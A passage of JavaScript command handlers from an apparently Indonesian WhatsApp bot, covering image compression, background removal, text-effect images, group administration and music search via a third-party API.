            teksInformasiCompress += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴜᴋᴜʀᴀɴ* ]\n`
            teksInformasiCompress += `│ ⬡ ꜱᴇʙᴇʟᴜᴍ : \`${dataHasilCompress.before.size_kb} ᴋʙ\`\n`
            teksInformasiCompress += `│ ⬡ ꜱᴇꜱᴜᴅᴀʜ : \`${dataHasilCompress.after.size_kb} ᴋʙ\`\n`
            teksInformasiCompress += `│ ⬡ ᴅɪʜᴇᴍᴀᴛ : \`${dataHasilCompress.saved.percent}% (${dataHasilCompress.saved.size_kb} ᴋʙ)\`\n`
            teksInformasiCompress += `│ ⬡ ᴅɪᴍᴇɴꜱɪ : \`${dataHasilCompress.dimensions.width}x${dataHasilCompress.dimensions.height}\`\n`
            teksInformasiCompress += `╰─⬣\n\n`
            teksInformasiCompress += `> ⬡ ɴɪʜ ɢᴀᴍʙᴀʀ ʟᴜ ᴜᴅᴀʜ ɢᴡ ᴄᴏᴍᴘʀᴇꜱꜱ ʙɪᴀʀ ʟᴇʙɪʜ ʀɪɴɢᴀɴ ᴛᴀᴘɪ ᴛᴇᴛᴇᴘ ᴋᴇᴄᴇ.`
            const kutipanPalsuCompress = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            await sock.sendMessage(jid, {
              image: { url: dataHasilCompress.compressed_url },
              caption: teksInformasiCompress.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: kutipanPalsuCompress })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesCompress) {
          console.error(errorProsesCompress)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ REMOVEBG ] -----------------------\\

      case 'removebg': {
        const objekPesanRemovebg = Object.values(msg.message || {})
        const konteksInfoRemovebg = objekPesanRemovebg.map(nilaiPesan => nilaiPesan?.contextInfo).find(infoKonteks => infoKonteks?.quotedMessage) || {}
        const pesanTerkutipRemovebg = konteksInfoRemovebg?.quotedMessage || null
        let tautanGambarRemovebg = text.trim()
        if (pesanTerkutipRemovebg && (pesanTerkutipRemovebg.imageMessage || pesanTerkutipRemovebg.documentMessage?.mimetype?.includes('image'))) {
          const { downloadContentFromMessage } = await import('elynn-baileys')
          const aliranDataRemovebg = await downloadContentFromMessage(pesanTerkutipRemovebg.imageMessage || pesanTerkutipRemovebg.documentMessage, 'image')
          let bufferGambarRemovebg = Buffer.from([])
          for await (const potonganDataRemovebg of aliranDataRemovebg) {
            bufferGambarRemovebg = Buffer.concat([bufferGambarRemovebg, potonganDataRemovebg])
          }
          tautanGambarRemovebg = await uploadToImgBB(bufferGambarRemovebg)
        }
        if (!tautanGambarRemovebg) return reply(sock, jid, '> ⬣ ʟᴜ ʜᴀʀᴜꜱ ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴀᴛᴀᴜ ᴍᴀꜱᴜᴋɪɴ ʟɪɴᴋ ɢᴀᴍʙᴀʀɴʏᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ʀᴇᴍᴏᴠᴇʙɢ ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const tautanApiRemovebg = `https://api.cuki.biz.id/api/editing/removebg?apikey=${cukiApiKey}&image=${encodeURIComponent(tautanGambarRemovebg)}`
          const kutipanPalsuRemovebg = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
          await sock.sendMessage(jid, {
            image: { url: tautanApiRemovebg },
            caption: `> 乂 *ʀᴇᴍᴏᴠᴇ ʙᴀᴄᴋɢʀᴏᴜɴᴅ\n> ⬡ ɴɪʜ ʙᴀᴄᴋɢʀᴏᴜɴᴅ ꜰᴏᴛᴏ ʟᴜ ᴜᴅᴀʜ ɢᴡ ʜᴀᴘᴜꜱ ʙᴇʀꜱɪʜ.`,
            contextInfo: {
              isForwarded: true,
              forwardingScore: 9999999,
              forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
              }
            }
          }, { quoted: kutipanPalsuRemovebg })
        } catch (errorProsesRemovebg) {
          console.error(errorProsesRemovebg)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ TOBLOCKY ] -----------------------\\

      case 'toblocky': {
        const objekPesanToblocky = Object.values(msg.message || {})
        const konteksInfoToblocky = objekPesanToblocky.map(nilaiPesan => nilaiPesan?.contextInfo).find(infoKonteks => infoKonteks?.quotedMessage) || {}
        const pesanTerkutipToblocky = konteksInfoToblocky?.quotedMessage || null
        let tautanGambarToblocky = text.trim()
        if (pesanTerkutipToblocky && (pesanTerkutipToblocky.imageMessage || pesanTerkutipToblocky.documentMessage?.mimetype?.includes('image'))) {
          const { downloadContentFromMessage } = await import('elynn-baileys')
          const aliranDataToblocky = await downloadContentFromMessage(pesanTerkutipToblocky.imageMessage || pesanTerkutipToblocky.documentMessage, 'image')
          let bufferGambarToblocky = Buffer.from([])
          for await (const potonganDataToblocky of aliranDataToblocky) {
            bufferGambarToblocky = Buffer.concat([bufferGambarToblocky, potonganDataToblocky])
          }
          tautanGambarToblocky = await uploadToImgBB(bufferGambarToblocky)
        }
        if (!tautanGambarToblocky) return reply(sock, jid, '> ⬣ ʟᴜ ʜᴀʀᴜꜱ ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴀᴛᴀᴜ ᴍᴀꜱᴜᴋɪɴ ʟɪɴᴋ ɢᴀᴍʙᴀʀɴʏᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛᴏʙʟᴏᴄᴋʏ ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const tautanApiToblocky = `https://api.cuki.biz.id/api/editing/toblocky?apikey=${cukiApiKey}&url=${encodeURIComponent(tautanGambarToblocky)}`
          const kutipanPalsuToblocky = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
          await sock.sendMessage(jid, {
            image: { url: tautanApiToblocky },
            caption: `> 乂 *ᴛᴏ ʙʟᴏᴄᴋʏ\n> ⬡ ɴɪʜ ɢᴀᴍʙᴀʀ ʟᴜ ᴜᴅᴀʜ ɢᴡ ᴜʙᴀʜ ᴊᴀᴅɪ ᴇꜰᴇᴋ ʙʟᴏᴄᴋʏ ᴋᴀʏᴀᴋ ᴍɪɴᴇᴄʀᴀꜰᴛ.`,
            contextInfo: {
              isForwarded: true,
              forwardingScore: 9999999,
              forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
              }
            }
          }, { quoted: kutipanPalsuToblocky })
        } catch (errorProsesToblocky) {
          console.error(errorProsesToblocky)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ TAGALL / EVERYONE ] -----------------------\\

      case 'tagall':
      case 'everyone': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoTagall = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoTagall) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoTagall.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)
        const messageText = text ? text : 'ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴘᴇꜱᴀɴ ᴅᴀʀɪ ᴀᴅᴍɪɴ'
        const participants = groupInfoTagall.participants
        const memberJids = getParticipantMentionJids(participants)
        let tagText = `> 乂 *ᴛᴀɢ ᴀʟʟ ᴍᴇᴍʙᴇʀꜱ*\n\n`
        tagText += `> ⬡ ᴘᴇꜱᴀɴ : \`${messageText}\`\n\n`
        tagText += `╭─[ ✦ *ᴅᴀꜰᴛᴀʀ ᴍᴇᴍʙᴇʀ* ]\n`
        for (let i = 0; i < participants.length; i++) {
          tagText += `│ ⬡ @${participants[i].id.split('@')[0]}\n`
        }
        tagText += `╰─⬣\n\n> ᴇʟʏɴɴ ᴀɪ`
        const fakeQuoted = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗬𝗡𝗡 𝗔𝗜' } }
        await sock.sendMessage(jid, {
          text: tagText.trim(),
          mentions: memberJids,
          contextInfo: {
            isForwarded: true,
            forwardingScore: 9999999,
            forwardedNewsletterMessageInfo: {
              newsletterJid: config.channelId,
              newsletterName: config.channelName,
              serverMessageId: 143
            }
          }
        }, { quoted: fakeQuoted })
        await reactDone()
        break
      }

      //---------------------[ SETNAME / SETNAMEGRUP ] -----------------------\\

      case 'setname':
      case 'setnamegrup': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoSetname2 = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoSetname2) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoSetname2.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)
        if (!groupInfoSetname2.isBotAdmin) return reply(sock, jid, msgText.botNotAdmin, msg)
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴀᴍᴀ ɢʀᴜᴘ ʙᴀʀᴜ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪɢᴀɴᴛɪ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ꜱᴇᴛɴᴀᴍᴇ ᴛᴏɴɢᴋʀᴏɴɢᴀɴ ᴇʟʏɴɴ`', msg)
        try {
          await sock.groupUpdateSubject(jid, text.trim())
          await reply(sock, jid, `> 乂 *ᴇʟʏɴɴ ᴀɪ*\n> ⬡ ɴᴀᴍᴀ ɢʀᴜᴘ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴜʙᴀʜ ᴍᴇɴᴊᴀᴅɪ : \`${text.trim()}\``, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ SETDESC / SETDESKRIPSI ] -----------------------\\

      case 'setdesc':
      case 'setdeskripsi': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoSetdesc = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoSetdesc) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoSetdesc.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)
        if (!groupInfoSetdesc.isBotAdmin) return reply(sock, jid, msgText.botNotAdmin, msg)
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴅᴇꜱᴋʀɪᴘꜱɪ ɢʀᴜᴘ ʙᴀʀᴜ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪɢᴀɴᴛɪ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ꜱᴇᴛᴅᴇꜱᴄ ᴅɪʟᴀʀᴀɴɢ ꜱᴘᴀᴍ`', msg)
        try {
          await sock.groupUpdateDescription(jid, text.trim())
          await reply(sock, jid, `> 乂 *ᴇʟʏɴɴ ᴀɪ*\n> ⬡ ᴅᴇꜱᴋʀɪᴘꜱɪ ɢʀᴜᴘ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴘᴇʀʙᴀʀᴜɪ.`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

//---------------------[ REVOKE / RESETLINK ] -----------------------\\

case 'revoke':
      case 'resetlink': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoRevoke = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoRevoke) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoRevoke.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)
        if (!groupInfoRevoke.isBotAdmin) return reply(sock, jid, msgText.botNotAdmin, msg)
        try {
          const newCode = await sock.groupRevokeInvite(jid)
          const newLink = `https://chat.whatsapp.com/${newCode}`

          const btn2 = new ButtonV2(sock)
          btn2.setTitle(`𝗲𝗹𝘆𝗻𝗻 𝗮𝗶`)
          btn2.setSubtitle(`𝗴𝗿𝗼𝘂𝗽 𝗺𝗮𝗻𝗮𝗴𝗲𝗿`)
          btn2.setBody(`> 乂 ᴇʟʏɴɴ ᴀɪ\n> ⬡ ᴛᴀᴜᴛᴀɴ ᴜɴᴅᴀɴɢᴀɴ ɢʀᴜᴘ ʙᴇʀʜᴀꜱɪʟ ᴅɪʀᴇꜱᴇᴛ.\n> ⬡ ʟɪɴᴋ ʙᴀʀᴜ : ${newLink}`)
          btn2.setFooter(`ᴘᴏᴡᴇʀᴇᴅ ʙʏ ᴇʟʏɴɴ ᴀɪ`)
          btn2.addPayload({ messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 } })
          btn2.addButton(`𝘀𝗮𝗹𝗶𝗻 𝗹𝗶𝗻𝗸`, newLink)

          await btn2.send(jid, { quoted: msg })
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ SETPPGRUP / SETPPGROUP ] -----------------------\\

      case 'setppgrup':
      case 'setppgroup': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoSetpp = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoSetpp) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoSetpp.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)
        if (!groupInfoSetpp.isBotAdmin) return reply(sock, jid, msgText.botNotAdmin, msg)

        const msgValues = Object.values(msg.message || {})
        const contextInfo = msgValues.map(v => v?.contextInfo).find(c => c?.quotedMessage) || {}
        const quotedMsg = contextInfo?.quotedMessage || null
        const imageMsg = msg.message?.imageMessage || quotedMsg?.imageMessage || quotedMsg?.documentMessage

        if (!imageMsg || (quotedMsg?.documentMessage && !quotedMsg.documentMessage.mimetype.includes('image'))) {
          return reply(sock, jid, '> ⬣ ᴋɪʀɪᴍ ɢᴀᴍʙᴀʀ ᴀᴛᴀᴜ ʀᴇᴘʟʏ ɢᴀᴍʙᴀʀ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ `.ꜱᴇᴛᴘᴘɢʀᴜᴘ`', msg)
        }

        try {
          const { downloadContentFromMessage } = await import('elynn-baileys')
          const stream = await downloadContentFromMessage(imageMsg, 'image')
          let buffer = Buffer.from([])
          for await (const chunk of stream) {
            buffer = Buffer.concat([buffer, chunk])
          }
          await sock.updateProfilePicture(jid, buffer)
          await reply(sock, jid, `> 乂 *ᴇʟʏɴɴ ᴀɪ*\n> ⬡ ꜰᴏᴛᴏ ᴘʀᴏꜰɪʟ ɢʀᴜᴘ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴘᴇʀʙᴀʀᴜɪ ꜱᴇꜱᴜᴀɪ ɢᴀᴍʙᴀʀ ʏᴀɴɢ ᴅɪᴋɪʀɪᴍ.`, msg)
        } catch (err) {
          console.error(err)
          await reply(sock, jid, '> ⬣ ɢᴀɢᴀʟ ᴍᴇɴɢᴜʙᴀʜ ꜰᴏᴛᴏ ᴘʀᴏꜰɪʟ ɢʀᴜᴘ. ᴘᴀꜱᴛɪᴋᴀɴ ᴜᴋᴜʀᴀɴ ɢᴀᴍʙᴀʀ ᴛɪᴅᴀᴋ ᴛᴇʀʟᴀʟᴜ ʙᴇꜱᴀʀ ᴀᴛᴀᴜ ꜰᴏʀᴍᴀᴛɴʏᴀ ᴛɪᴅᴀᴋ ᴅɪᴅᴜᴋᴜɴɢ.', msg)
        }
        await reactDone()
        break
      }

      //---------------------[ 1917STYLE / ADVANCEDGLOW / BLACKPINKLOGO / +27 ALIAS ] -----------------------\\

      case '1917style':
      case 'advancedglow':
      case 'blackpinklogo':
      case 'blackpinkstyle':
      case 'cartoonstyle':
      case 'deletingtext':
      case 'dragonball':
      case 'effectclouds':
      case 'flag3dtext':
      case 'flagtext':
      case 'freecreate':
      case 'galaxy':
      case 'galaxywallpaper':
      case 'glitchtext':
      case 'glowingtext':
      case 'gradienttext':
      case 'lighteffects':
      case 'logomaker':
      case 'makingneon':
      case 'luxurygold':
      case 'papercutstyle':
      case 'neonglitch':
      case 'royaltext':
      case 'pixelglitch':
      case 'summerbeach':
      case 'sandsummer':
      case 'underwatertext':
      case 'typographytext':
      case 'writetext':
      case 'watercolortext': {
        const teksMasukanEphoto = text || (msg.message?.extendedTextMessage?.contextInfo?.quotedMessage?.conversation) || (msg.message?.extendedTextMessage?.contextInfo?.quotedMessage?.extendedTextMessage?.text)
        if (!teksMasukanEphoto) return reply(sock, jid, `> ⬣ ʟᴜ ʙᴇʟᴜᴍ ᴍᴀꜱᴜᴋɪɴ ᴛᴇᴋꜱ ʏᴀɴɢ ᴍᴀᴜ ᴅɪʙɪᴋɪɴ ᴇᴘʜᴏᴛᴏ ɴʏᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : .${cmd} ᴇʟɪɴɴ`, msg)
        try {
          const tautanApiEphotoLengkap = `https://api.cuki.biz.id/api/ephoto/${cmd}?apikey=${cukiApiKey}&query=${encodeURIComponent(teksMasukanEphoto.trim())}`
          const kutipanPalsuEphoto = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
          await sock.sendMessage(jid, {
            image: { url: tautanApiEphotoLengkap },
            caption: `> 乂 *ᴇᴘʜᴏᴛᴏ\n> ⬡ ᴛɪᴘᴇ : \`${cmd.toUpperCase()}\`\n> ⬡ ɴɪʜ ɢᴀᴍʙᴀʀ ʟᴜ ᴜᴅᴀʜ ᴊᴀᴅɪ, ᴋᴇʀᴇɴ ᴋᴀɴ ɢᴡ ʙᴜᴀᴛɪɴ.`,
            contextInfo: {
              isForwarded: true,
              forwardingScore: 9999999,
              forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
              }
            }
          }, { quoted: kutipanPalsuEphoto })
        } catch (errorProsesEphoto) {
          console.error(errorProsesEphoto)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ AMUSIC / APPLEMUSICSEARCH ] -----------------------\\

      case 'amusic':
      case 'applemusicsearch': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴊᴜᴅᴜʟ ʟᴀɢᴜ ᴀᴛᴀᴜ ǫᴜᴇʀʏ ᴘᴇɴᴄᴀʀɪᴀɴ ᴀᴘᴘʟᴇ ᴍᴜꜱɪᴄ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴀᴍᴜꜱɪᴄ ᴅᴇᴄᴇᴍʙᴇʀ ɴᴇᴄᴋ ᴅᴇᴇᴘ`', msg)
        try {
          const responApiSearchAmusic = await axios.get(`https://api.cuki.biz.id/api/search/amusic?apikey=${cukiApiKey}&query=${encodeURIComponent(text.trim())}&region=id`)
          if (responApiSearchAmusic.data && responApiSearchAmusic.data.statusCode === 200 && responApiSearchAmusic.data.status) {
            const dataPencarianAmusic = responApiSearchAmusic.data.data
            const daftarHasilAmusic = dataPencarianAmusic.results || []
            if (daftarHasilAmusic.length === 0) return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ʜᴀꜱɪʟ ᴘᴇɴᴄᴀʀɪᴀɴ ʏᴀɴɢ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴜɴᴛᴜᴋ ǫᴜᴇʀʏ ᴛᴇʀꜱᴇʙᴜᴛ.', msg)
            let teksPencarianAmusic = `> 乂 *𝗔𝗣𝗣𝗟𝗘 𝗠𝗨𝗦𝗜𝗖\n\n`
            teksPencarianAmusic += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴘᴇɴᴄᴀʀɪᴀɴ* ]\n`
            teksPencarianAmusic += `│ ⬡ Qᴜᴇʀʏ : \`${dataPencarianAmusic.query}\`\n`
            teksPencarianAmusic += `│ ⬡ ᴛᴏᴛᴀʟ ʜᴀꜱɪʟ : \`${dataPencarianAmusic.total}\`\n`
            teksPencarianAmusic += `│ ⬡ ʀᴇɢɪᴏɴ : \`${dataPencarianAmusic.region.toUpperCase()}\`\n`
            teksPencarianAmusic += `╰─⬣\n\n`
            teksPencarianAmusic += `> ⬡ ꜱɪʟᴀᴋᴀɴ ᴘɪʟɪʜ ʜᴀꜱɪʟ ᴘᴇɴᴄᴀʀɪᴀɴ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ ᴍᴇʟᴀʟᴜɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ɪɴɪ.`
            const barisPilihanAmusic = daftarHasilAmusic.map((hasilPencarianAmusic) => ({
              title: `🎵 ${hasilPencarianAmusic.title.slice(0, 60)}`,
              id: `${config.prefix}musicapple ${hasilPencarianAmusic.link}`,
              description: `𝗮𝗿𝘁𝗶𝘀𝘁: ${hasilPencarianAmusic.artist.slice(0, 50)}`
            }))
            const gambarUtamaAmusic = daftarHasilAmusic[0].image
            let headerDinamisAmusic = null
            try {
              const objekMediaAmusic = await prepareWAMessageMedia(
                { image: { url: gambarUtamaAmusic } },
                { upload: sock.waUploadToServer }
              )
              if (objekMediaAmusic && objekMediaAmusic.imageMessage) {
                headerDinamisAmusic = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: objekMediaAmusic.imageMessage
                }
              }
            } catch (errorMediaAmusic) {}
            const pesanInteraktifAmusic = {
              body: { text: teksPencarianAmusic.trim() },
              footer: { text: `✦ ᴀᴘᴘʟᴇ ᴍᴜsɪᴄ sᴇᴀʀᴄʜ sʏsᴛᴇᴍ` },
              ...(headerDinamisAmusic ? { header: headerDinamisAmusic } : {}),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  bottom_sheet: {
                    in_thread_buttons_limit: 2,
                    divider_indices: [],
                    list_title: '乂 𝗣𝗜𝗟𝗜𝗛 𝗠𝗨𝗦𝗜𝗞',
                    button_title: '🎵 𝗣𝗜𝗟𝗜𝗛 𝗠𝗨𝗦𝗜𝗞'
                  }
                }),
                buttons: [
                  {
                    name: 'single_select',
                    buttonParamsJson: JSON.stringify({
                      title: '🎵 𝗣𝗜𝗟𝗜𝗛 𝗠𝗨𝗦𝗜𝗞',
                      sections: [
                        {
                          title: '✦ 𝗱𝗮𝗳𝘁𝗮𝗿 𝗵𝗮𝘀𝗶𝗹 𝗽𝗲𝗻𝗰𝗮𝗿𝗶𝗮𝗻',
                          highlight_label: 'ᴅᴏᴡɴʟᴏᴀᴅ',
                          rows: barisPilihanAmusic.slice(0, 10)
                        }
                      ]
                    })
                  }
                ]
              }
            }
            const pesanKirimAmusic = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: pesanInteraktifAmusic
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            await sock.relayMessage(jid, pesanKirimAmusic.message, { messageId: pesanKirimAmusic.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorPencarianAmusic) {
          console.error(errorPencarianAmusic)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ PLAY / PLAYAUDIO ] -----------------------\\

      case 'play':
      case 'playaudio': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴊᴜᴅᴜʟ ʟᴀɢᴜ ᴀᴛᴀᴜ ǫᴜᴇʀʏ ᴘᴇɴᴄᴀʀɪᴀɴ ʏᴏᴜᴛᴜʙᴇ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴘᴜᴛᴀʀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴘʟᴀʏ ʜɪɴᴅɪᴀ ᴍᴀꜱᴀʟᴀʜ ᴍᴀꜱᴀ ᴅᴇᴘᴀɴ`', msg)
        try {
          const informasiVideoPlayYt = await searchYoutube(text.trim())
          if (informasiVideoPlayYt) {

            const barisPilihanKualitas = [
              {
                title: '🎧 𝗱𝗼𝘄𝗻𝗹𝗼𝗮𝗱 𝗠𝗣𝟯',
                id: `${config.prefix}ytdl ${informasiVideoPlayYt.url} | mp3`,
                description: '𝗱𝗼𝘄𝗻𝗹𝗼𝗮𝗱 𝗮𝘂𝗱𝗶𝗼 𝗺𝗽𝟯 𝗹𝗮𝗻𝗴𝘀𝘂𝗻𝗴'
              }
            ]
            let teksInformasiYoutube = `> 乂 *𝗣𝗟𝗔𝗬 𝗬𝗢𝗨𝗧𝗨𝗕𝗘\n\n`
            teksInformasiYoutube += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴠɪᴅᴇᴏ* ]\n`
            teksInformasiYoutube += `│ ⬡ ᴊᴜᴅᴜʟ : \`${informasiVideoPlayYt.title}\`\n`
            teksInformasiYoutube += `│ ⬡ ᴄʜᴀɴɴᴇʟ : \`${informasiVideoPlayYt.channel}\`\n`
            teksInformasiYoutube += `│ ⬡ ᴅᴜʀᴀꜱɪ : \`${informasiVideoPlayYt.durationFormatted}\`\n`
            teksInformasiYoutube += `│ ⬡ ᴠɪᴇᴡꜱ : \`${informasiVideoPlayYt.views.toLocaleString('id-ID')}\`\n`
